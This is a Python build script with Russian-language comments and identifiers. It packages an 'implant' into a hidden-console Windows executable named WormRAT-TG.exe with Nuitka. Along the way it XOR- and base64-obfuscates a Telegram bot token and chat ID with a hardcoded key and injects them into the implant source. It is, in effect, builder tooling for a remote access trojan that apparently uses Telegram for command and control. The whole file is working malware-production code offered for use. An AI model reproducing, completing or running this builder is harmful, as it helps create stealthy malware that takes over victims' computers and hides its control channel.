#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Сборка импланта: Nuitka + XOR-шифрование токена и chat_id
import base64
import os
import sys
import subprocess

XOR_KEY = b"wormshadow2024"

def зашифровать(s: str) -> str:
    raw = s.encode("utf-8")
    return base64.b64encode(
        bytes(c ^ XOR_KEY[i % len(XOR_KEY)] for i, c in enumerate(raw))
    ).decode()

def собрать(токен: str, чат: str):
    токен_b64 = зашифровать(токен)
    чат_b64 = зашифровать(чат)

    исходник = open("implant/implant.py", encoding="utf-8").read()
    исходник = исходник.replace("ВСТАВЬ_TOKEN_B64", токен_b64)
    исходник = исходник.replace("ВСТАВЬ_CHAT_B64", чат_b64)

    os.makedirs("build_tmp", exist_ok=True)
    with open("build_tmp/implant_enc.py", "w", encoding="utf-8") as f:
        f.write(исходник)

    аргументы = [
        sys.executable, "-m", "nuitka",
        "--onefile",
        "--standalone",
        "--windows-console-mode=disable",
        "--output-dir=dist",
        "--output-filename=WormRAT-TG.exe",
        "--remove-output",
        "--assume-yes-for-downloads",
        "--lto=yes",
        "--strip",
    ]
    if os.path.exists("implant/icon.ico"):
        аргументы.append("--windows-icon-from-ico=implant/icon.ico")
    аргументы.append("build_tmp/implant_enc.py")

    print("[*] " + " ".join(аргументы))
    subprocess.run(аргументы, check=True)

def main():
    args = sys.argv[1:]
    if "--enc" in args:
        i = args.index("--enc")
        т = args[i + 1] if i + 1 < len(args) else ""
        ч = args[i + 2] if i + 2 < len(args) else ""
        print("TOKEN_B64 =", зашифровать(т))
        print("CHAT_B64  =", зашифровать(ч))
        return

    токен = os.environ.get("WORM_TG_TOKEN", "")
    чат = os.environ.get("WORM_TG_CHAT", "")
    if not токен or not чат:
        print("Использование:")
        print("  WORM_TG_TOKEN=... WORM_TG_CHAT=... python build.py")
        sys.exit(1)
    собрать(токен, чат)

if __name__ == "__main__":
    main()
